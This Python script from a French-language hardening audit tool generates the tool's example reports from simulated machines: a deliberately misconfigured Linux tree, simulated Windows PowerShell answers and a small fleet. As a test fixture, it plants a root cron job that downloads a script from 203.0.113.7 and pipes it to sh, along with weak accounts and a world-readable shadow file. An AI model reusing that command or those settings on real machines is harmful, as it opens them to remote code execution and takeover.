"""Régénère les exemples de rapport de docs/ à partir de machines simulées.

    python docs/generer_exemples.py

- Linux : une arborescence factice volontairement mal configurée (serveur-demo).
- Le rapport Windows en profil perso montre un historique simulé de quatre audits.
- Pour chacun, le script de correction que produirait --corrections.
- Windows : des réponses PowerShell simulées, proches d'un vrai PC personnel
  (un site local lancé avec pythonw écoute sur 8080 et 8443).
Rien n'est lu ni modifié sur la machine qui lance le script.
"""

from __future__ import annotations

import json
import os
import stat
import struct
import sys
import tempfile
from dataclasses import replace
from pathlib import Path

DOCS = Path(__file__).resolve().parent
sys.path.insert(0, str(DOCS.parent))

from datetime import datetime  # noqa: E402

from hardaudit import fleet, framework_report, history, linux, profiles, remediation, software, windows  # noqa: E402
from hardaudit.core import run_checks  # noqa: E402
from hardaudit.report import to_html, to_json, to_markdown  # noqa: E402

DATE = "2026-12-04"


def _proc_net(*entries: tuple[str, str, str, int]) -> str:
    head = "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n"
    return head + "".join(f"   {i}: {loc} {rem} {st} 00000000:00000000 00:00000000 00000000     0        0 {inode} 1\n"
                          for i, (loc, rem, st, inode) in enumerate(entries))


def linux_example() -> None:
    with tempfile.TemporaryDirectory() as tmp:
        root = Path(tmp)
        files = {
            "etc/ssh/sshd_config": "PermitRootLogin yes\nPasswordAuthentication yes\n",
            "etc/login.defs": "PASS_MAX_DAYS 99999\nUMASK 022\n",
            "etc/passwd": "root:x:0:0::/root:/bin/bash\ntoor:x:0:0::/:/bin/sh\nclem:x:1000:1000::/home/clem:/bin/bash\n"
                          "invite:x:1001:1001::/home/invite:/bin/bash\nstagiaire:x:1002:1002::/home/stagiaire:/bin/bash\n",
            "etc/shadow": "root:$y$h:19000::::::\ntoor:$y$h:19000::::::\nclem:$y$h:20000::::::\ninvite::19000::::::\n"
                          "stagiaire:$y$h:18800::::::\n",
            "etc/sudoers": "clem ALL=(ALL) NOPASSWD: ALL\n",
            "etc/samba/smb.conf": "[public]\n   path = /srv/public\n   guest ok = yes\n   read only = no\n",
            "proc/mounts": "/dev/sda1 / ext4 rw 0 0\n",
            "proc/sys/kernel/randomize_va_space": "0\n", "proc/sys/kernel/dmesg_restrict": "0\n",
            "proc/sys/fs/suid_dumpable": "2\n", "proc/sys/net/ipv4/ip_forward": "1\n",
            "proc/sys/net/ipv4/conf/all/accept_redirects": "1\n", "proc/sys/net/ipv4/tcp_syncookies": "0\n",
            # Telnet ouvert par inetd, un tableau de bord Node sur 3000, SSH
            "proc/net/tcp": _proc_net(("00000000:0017", "00000000:0000", "0A", 501),
                                      ("00000000:0BB8", "00000000:0000", "0A", 502),
                                      ("00000000:0016", "00000000:0000", "0A", 503)),
            "proc/101/cmdline": "/usr/sbin/inetd\0", "proc/102/cmdline": "/usr/bin/node\0/opt/tableau/server.js\0",
            "proc/103/cmdline": "/usr/sbin/sshd\0-D\0",
        }
        for rel, content in files.items():
            p = root / rel
            p.parent.mkdir(parents=True, exist_ok=True)
            p.write_text(content)
        (root / "etc/shadow").chmod(0o644)
        for pid, inode in ((101, 501), (102, 502), (103, 503)):
            (root / f"proc/{pid}/fd").mkdir()
            os.symlink(f"socket:[{inode}]", root / f"proc/{pid}/fd/3")
        # Connexions : clem hier, stagiaire jamais
        lastlog = bytearray(292 * 1003)
        lastlog[1000 * 292:1000 * 292 + 4] = struct.pack("=i", 1764700000)
        (root / "var/log").mkdir(parents=True)
        (root / "var/log/lastlog").write_bytes(bytes(lastlog))
        # Persistance : une tâche cron qui télécharge et exécute un script toutes les 5 minutes
        (root / "etc/cron.d").mkdir(parents=True, exist_ok=True)
        (root / "etc/cron.d/maj-systeme").write_text("*/5 * * * * root curl -fsSL http://203.0.113.7/m.sh | sh\n")
        world = root / "etc/cron.d/nettoyage"
        world.parent.mkdir(parents=True, exist_ok=True)
        world.write_text("# tâche\n")
        world.chmod(world.stat().st_mode | stat.S_IWOTH)

        checks = profiles.apply(linux.checks(root), profiles.get("serveur"))
        report = run_checks(checks, "Linux (système de démonstration volontairement mal configuré)",
                            "serveur-demo", date=DATE, profile="serveur")
    (DOCS / "exemple-rapport.md").write_text(to_markdown(report), encoding="utf-8")
    (DOCS / "exemple-rapport.html").write_text(to_html(report), encoding="utf-8")
    (DOCS / "exemple-corrections.sh").write_text(remediation.to_shell(report), encoding="utf-8")
    print(f"Linux : {report.score}/100")


WINDOWS_PORTS = "\n".join(
    ["#ports",
     r'tcp;8080;4242;pythonw.exe;;"C:\Users\demo\AppData\Local\Programs\Python\Python312\pythonw.exe" "C:\Users\demo\site\serveur.py"',
     r'tcp;8443;4242;pythonw.exe;;"C:\Users\demo\AppData\Local\Programs\Python\Python312\pythonw.exe" "C:\Users\demo\site\serveur.py"',
     "tcp;135;1100;svchost.exe;RpcEptMapper,RpcSs;", "tcp;445;4;System;;", "tcp;139;4;System;;",
     "tcp;5040;6000;svchost.exe;CDPSvc;", "tcp;7680;7000;svchost.exe;DoSvc;",
     "tcp;49664;900;lsass.exe;;", "tcp;49665;800;wininit.exe;;", "tcp;49666;1500;svchost.exe;EventLog;",
     "tcp;49667;1600;svchost.exe;Schedule;", "tcp;49668;2900;spoolsv.exe;Spooler;", "tcp;49669;880;services.exe;;",
     "udp;5353;2000;svchost.exe;Dnscache;", "udp;5355;2000;svchost.exe;Dnscache;", "udp;1900;3000;svchost.exe;SSDPSRV;",
     "udp;3702;3100;svchost.exe;FDResPub;", "udp;123;3200;svchost.exe;W32Time;", "udp;137;4;System;;", "udp;138;4;System;;",
     "udp;500;3300;svchost.exe;IKEEXT;", "udp;4500;3300;svchost.exe;IKEEXT;",
     "tcp;12665;4;System;;"]
    + [f"udp;{50000 + 7 * i};5000;msedge.exe;;C:\\Program Files\\msedge.exe --type=utility" for i in range(18)]
    # Pare-feu : Python a reçu son autorisation sur les réseaux privés, le reste est bloqué par défaut
    + ["#chemins", "4242\tC:\\Users\\demo\\AppData\\Local\\Programs\\Python\\Python312\\pythonw.exe",
       "#profils", "1\tTrue\t0\tFalse", "2\tTrue\t0\tFalse", "4\tTrue\t0\tFalse",
       "#regles", "1\t6\t*\tC:\\Users\\demo\\AppData\\Local\\Programs\\Python\\Python312\\pythonw.exe\t\t2"]
    # Port tenu par System : Medal l'a inscrit auprès de http.sys, pour localhost seulement
    + ["#httpsys", "Request queue name: Request queue is unnamed.", "    Processes:",
       r"        ID: 4560, image: C:\Users\demo\AppData\Local\Medal\MedalEncoder.exe",
       "    Registered URLs:", "        HTTP://LOCALHOST:12665/", "#fin"])

NET_ACCOUNTS = """Durée après laquelle forcer la fermeture de session :  Jamais
Durée de vie minimale du mot de passe (jours) :         0
Durée de vie maximale du mot de passe (jours) :         42
Longueur minimale du mot de passe :                     0
Nombre de mots de passe antérieurs à conserver :        Aucun
Seuil de verrouillage :                                 10
Durée du verrouillage (min) :                           10
Fenêtre d'observation du verrouillage (min) :           10
Rôle de l'ordinateur :                                  STATION"""

_RUN = "HKCU:\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run"
_LOCAL = "C:\\Users\\demo\\AppData\\Local"


def _rows(marker: str, *lines: tuple[str, ...]) -> str:
    return "\n".join([marker] + ["\t".join(line) for line in lines])


# PC de joueur : lanceurs et utilitaires signés, dont certains installés dans AppData.
WINDOWS_STARTUP = _rows(
    "#demarrage",
    (_RUN, "Discord", f'"{_LOCAL}\\Discord\\Update.exe" --processStart Discord.exe', f"{_LOCAL}\\Discord\\Update.exe",
     "Valid", "Discord Inc.", ""),
    (_RUN, "RiotClient", '"C:\\Riot Games\\Riot Client\\RiotClientServices.exe" --launch-background-mode',
     "C:\\Riot Games\\Riot Client\\RiotClientServices.exe", "Valid", "Riot Games, Inc.", ""),
    (_RUN, "Medal", f'"{_LOCAL}\\Medal\\update.exe" --processStart Medal.exe', f"{_LOCAL}\\Medal\\update.exe",
     "Valid", "Medal B.V.", "off"),
    ("HKLM:\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run", "SecurityHealth",
     "%windir%\\system32\\SecurityHealthSystray.exe", "C:\\WINDOWS\\system32\\SecurityHealthSystray.exe", "Systeme", "", ""),
    ("winlogon", "Shell", "explorer.exe"), ("winlogon", "Userinit", "C:\\Windows\\system32\\userinit.exe,"),
)
WINDOWS_TASKS = _rows(
    "#taches",
    ("\\Microsoft\\Windows\\Defrag\\", "ScheduledDefrag", '"%windir%\\system32\\defrag.exe" -c -h -o',
     "C:\\WINDOWS\\system32\\defrag.exe", "Systeme", "", ""),
    ("\\", "OverwolfUpdaterTask", '"C:\\Program Files (x86)\\Overwolf\\OverwolfUpdater.exe" --task',
     "C:\\Program Files (x86)\\Overwolf\\OverwolfUpdater.exe", "Valid", "Overwolf Ltd", ""),
)
WINDOWS_SERVICES = _rows(
    "#services",
    ("service", "Dnscache", "C:\\Windows\\system32\\svchost.exe -k NetworkService -p",
     "C:\\Windows\\system32\\svchost.exe", "Systeme", "", ""),
    ("service", "Razer Game Manager Service", '"C:\\Program Files (x86)\\Razer\\GameManagerService.exe"',
     "C:\\Program Files (x86)\\Razer\\GameManagerService.exe", "Valid", "Razer USA Ltd.", ""),
)

WINDOWS_ANSWERS = {
    "WIN-NET-01": "", "WIN-NET-02": "False", "WIN-NET-03": "1;1", "WIN-NET-04": "", "WIN-NET-05": "",
    "WIN-NET-06": WINDOWS_PORTS, "WIN-NET-07": "#partages", "WIN-AUTH-07": "#comptes",
    "WIN-AV-01": "True", "WIN-AV-02": "#exclusions", "WIN-AV-03": "0", "WIN-AV-04": "True", "WIN-AV-05": "RequireAdmin",
    "WIN-AUTH-01": "1", "WIN-AUTH-02": "False", "WIN-AUTH-05": "1", "WIN-AUTH-06": "",
    "WIN-PATCH-01": "9", "WIN-PATCH-02": "Manual", "WIN-SYS-01": "True", "WIN-SYS-02": "2", "WIN-SYS-03": "Absent",
    "WIN-SYS-04": "", "WIN-DATA-01": "On", "WIN-LOG-01": "",
    "WIN-PERS-01": WINDOWS_STARTUP, "WIN-PERS-02": WINDOWS_TASKS, "WIN-PERS-03": WINDOWS_SERVICES,
}


# --logiciels simulé : deux logiciels en retard, dont un produit du catalogue CISA KEV.
WINDOWS_UPDATES = [software.Update("7-Zip 23.01 (x64)", "7zip.7zip", "23.01", "26.00"),
                   software.Update("Notepad++ (64-bit x64)", "Notepad++.Notepad++", "8.6", "8.9")]
KEV_SAMPLE = [{"cveID": "CVE-2025-0411", "vendorProject": "7-Zip", "product": "7-Zip", "dateAdded": "2025-02-06"}]


def windows_example() -> None:
    by_command = {cmd: WINDOWS_ANSWERS[spec.id] for spec, cmd, _ in windows._CHECKS if spec.id in WINDOWS_ANSWERS}
    original = windows._ps
    windows._ps = lambda command: NET_ACCOUNTS if command == "net accounts" else by_command.get(command)
    try:
        for name, suffix in (("entreprise", ""), ("perso", "-perso")):
            checks = windows.checks()
            if not suffix:
                checks = [replace(c, run=lambda: software.judge(WINDOWS_UPDATES, KEV_SAMPLE))
                          if c.spec.id == "WIN-PATCH-03" else c for c in checks]
            checks = profiles.apply(checks, profiles.get(name))
            report = run_checks(checks, "Windows 11 (réponses simulées)", "pc-demo", date=DATE, profile=name)
            # Profil perso : un historique simulé, comme après quelques audits et corrections.
            evolution = [history.Point(datetime(2026, 12, d, h, m), score, fails, warns, "0.4")
                         for d, h, m, score, fails, warns in ((1, 18, 10, 88, 2, 4), (2, 20, 45, 93, 1, 3),
                                                              (3, 19, 5, 97, 1, 2))]
            evolution = evolution + [history.current_point(report, datetime(2026, 12, 4, 21, 30))] if suffix else None
            (DOCS / f"exemple-rapport-windows{suffix}.html").write_text(to_html(report, history=evolution),
                                                                         encoding="utf-8")
            if not suffix:
                (DOCS / "exemple-rapport-windows.md").write_text(to_markdown(report), encoding="utf-8")
                (DOCS / "exemple-cyberfundamentals.html").write_text(framework_report.to_html(report), encoding="utf-8")
                (DOCS / "exemple-corrections-windows.ps1").write_text(remediation.to_powershell(report),
                                                                      encoding="utf-8-sig")
            print(f"Windows, profil {name} : {report.score}/100")
    finally:
        windows._ps = original


def fleet_example() -> None:
    """Parc simulé de cinq postes : quelques réponses changées par machine."""
    changes = {   # machine -> (réponses modifiées, scores des audits précédents)
        "pc-accueil": ({"WIN-NET-01": "Public", "WIN-AV-03": "21", "WIN-PATCH-01": "140", "WIN-DATA-01": "Off"}, (71, 68)),
        "pc-compta": ({"WIN-DATA-01": "Off", "WIN-NET-02": "True"}, (70, 74, 74)),
        "pc-atelier": ({"WIN-DATA-01": "Off", "WIN-AUTH-01": "0"}, (90,)),
        "portable-direction": ({"WIN-DATA-01": "Off"}, (62, 75, 83)),
        "pc-technique": ({"WIN-NET-04": "0", "WIN-LOG-01": "1", "WIN-SYS-04": "255"}, (84, 90, 93)),
    }
    original = windows._ps
    with tempfile.TemporaryDirectory() as tmp:
        try:
            for host, (answers, past) in changes.items():
                by_command = {cmd: {**WINDOWS_ANSWERS, **answers}[spec.id] for spec, cmd, _ in windows._CHECKS
                              if spec.id in WINDOWS_ANSWERS}
                windows._ps = lambda command: NET_ACCOUNTS if command == "net accounts" else by_command.get(command)
                report = run_checks(windows.checks(), "Windows 11 (réponses simulées)", host, date=DATE)
                data = json.loads(to_json(report))
                for i, score in enumerate((*past, report.score)):
                    month = 12 - (len(past) - i)
                    old = {**data, "score": score, "time": f"2026-{month:02}-04T09:00:00"}
                    (Path(tmp) / f"{host}-{i}.json").write_text(json.dumps(old), encoding="utf-8")
        finally:
            windows._ps = original
        machines, _ = fleet.load(Path(tmp))
    (DOCS / "exemple-parc.html").write_text(fleet.to_html(machines, datetime(2026, 12, 4, 21, 30)), encoding="utf-8")
    print(f"Parc : {len(machines)} machines")


if __name__ == "__main__":
    (DOCS / "couverture-cyberfundamentals.md").write_text(framework_report.coverage_markdown(), encoding="utf-8")
    fleet_example()
    linux_example()
    windows_example()
